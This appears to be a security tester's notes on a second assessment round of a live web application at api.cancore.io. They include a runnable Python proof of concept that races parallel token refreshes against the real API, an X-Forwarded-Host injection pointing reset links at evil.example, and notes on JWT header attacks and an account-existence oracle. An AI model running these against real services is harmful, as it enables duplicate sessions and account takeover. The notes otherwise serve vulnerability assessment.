# Cancore Round 2 — 2026-09-04 (api.cancore.io)

Second pass on Cancore (Vite SPA + NestJS + Keycloak realm `AppUser` + Canton ledger). Round 1 baseline: see `case-study-cancore.md`. Probe account: fresh register → JWT works on all read APIs despite `status:PENDING`/`emailVerified:false` (C1 bypass still live).

## NEW finding: Refresh token rotation race (MEDIUM-HIGH)

Parallel refreshes with the SAME refresh token beat the rotation check:

| Run | Parallel reqs | 200-responses | Notes |
|-----|--------------|---------------|-------|
| 1   | 6            | 5             | 316ms total |
| 2   | 8            | 3             | 3/4 resulting JWTs valid on `/auth/me` |
| 3   | 8            | 4             | reproducible |

Repro (threaded, self-contained):

```python
import json, urllib.request, urllib.error, threading, time
B = "https://api.cancore.io"
def post(path, body, timeout=12):
    req = urllib.request.Request(B+path, data=json.dumps(body).encode(),
        headers={"Content-Type":"application/json","User-Agent":"curl/8.5.0"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r: return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read())
        except: return e.code, {}
st, resp = post("/auth/login", {"email":"...","password":"..."})
rt = resp.get("refreshToken","")
results = [None]*8
def worker(i): results[i] = post("/auth/refresh", {"refreshToken": rt})
ts = [threading.Thread(target=worker, args=(i,)) for i in range(8)]
for t in ts: t.start()
for t in ts: t.join()
print(sum(1 for c,b in results if c==200 and b.get("token")), "of 8 won the race")
```

**Impact calibration (do not overclaim):**
- Each race winner gets a fresh VALID access JWT (~1h) → N duplicate sessions from one stolen RT.
- The RT chain itself dies after the race (only one lineage survives; RTs minted during the race were single-use dead in testing: 0/3 refreshable).
- "Logout all devices" does not kill duplicate access tokens until expiry.
- Rate MEDIUM-HIGH; CRITICAL only when chained with token theft (XSS, log leak). Backend error surfaced: `Keycloak Refresh failed: 400 invalid_grant` on the loser — rotation enforced by Keycloak, race window is in the backend's accept path.

## X-Forwarded-Host poisoning — accepted, impact unproven

- Swapped `Host:` header → Cloudflare 403 (expected).
- `X-Forwarded-Host: evil.example` (+`X-Forwarded-Proto: https`) on `/auth/forgot-password` AND `/auth/resend-verification` → `{"success":true}` 200. Backend trusts XFH for link generation.
- Impact NOT proven: the verification/reset emails never delivered (see below), so the actual link host could not be inspected. Report as "injection accepted, impact unproven" — not as confirmed ATO.

## Email pipeline dead (independent MEDIUM finding)

4 delivery attempts over ~10 min to two addresses (gmail + resend + forgot-password x2): zero arrival (INBOX/Spam/All Mail checked). MX = mailgun.org + google, DMARC p=quarantine. Consequence: password reset = permanent lockout for real users; also blocks any email-gated exploit chain from being verified. Minor sibling: resend limiter leaks internal `retryAfter` countdown in the 429 body.

## On-chain HTLC audit — CLEAN (honesty example)

- Contracts: ARB `0x1794fe17...378b` (source VERIFIED via Blockscout v2, Solidity 0.8.33), BNB+RH `0xB3f8BD76...13F76` (bytecode identical, 6997B). Live usage: 28 claims + 22 locks in one day; balance 58.84 USDC + 0.0375 WETH + 762 ARB.
- Checks that passed: CEI correct (`delete locks` before `safeTransfer` in both `claim` and `retake`); claim gated to receiver (`msg.sender != receiver → revert`); lockKey = `keccak256(abi.encodePacked(hashValue, senderAddress))` → no cross-lock preimage replay; clean claim/retake timestamp boundary (no overlap); `lock()` rejects self-receive; balance-delta check catches fee-on-transfer.
- `Claimed` event reveals preimage (by design, HTLC); no preimage min-length → weak user preimages brute-forceable (LOW, user education).
- Owner = EOA `0x6A8FAA...` via EIP-7702 delegation (Blockscout `implementations` shows `EIP7702StatelessDeleGator`) — single key can set feeRate to 50% (MAX_FEE_RATE/2 enforced cap) instantly across chains. Centralization trust assumption, NOT a bug — report as informational.
- Decoder note: lock tx selector was `f331e91f` with 5 words: w0=hashValue, w1=unlockTime, w2=amount, w3=token, w4=receiver. 4byte had mislabeled it; decode from actual calldata, not DB name.

## Verified-solid surfaces (don't blindly re-test)

- `/admin/*` with user JWT → 403 `Insufficient role` (role check server-side).
- `/auth/internal/worker-*`, `/admin/lp/*` (spec says no security) → 403 `Invalid LP service token` — separate service token; OpenAPI `security: []` ≠ unauth (reconfirms pitfall 47).
- JWT `jku` injection, `kid` traversal → 401 (Keycloak ignores attacker JWKS headers).
- CORS: no ACAO reflection for evil/null origins.
- Reset token: UUID-strict validation, generic 404, no info leak.
- TG link-code: 22-char base64url, binding only via bot flow (no API confirm endpoint).
- `/tokens/lp/deposit-transfer/prepare` → `partyId not found in JWT` for PENDING accounts (verification gate effective on write paths).
- Existence oracle reconfirmed: `/htlc/orphaned-locks/{orderId}` → 200 `[]` for valid-foreign vs 404 unknown.
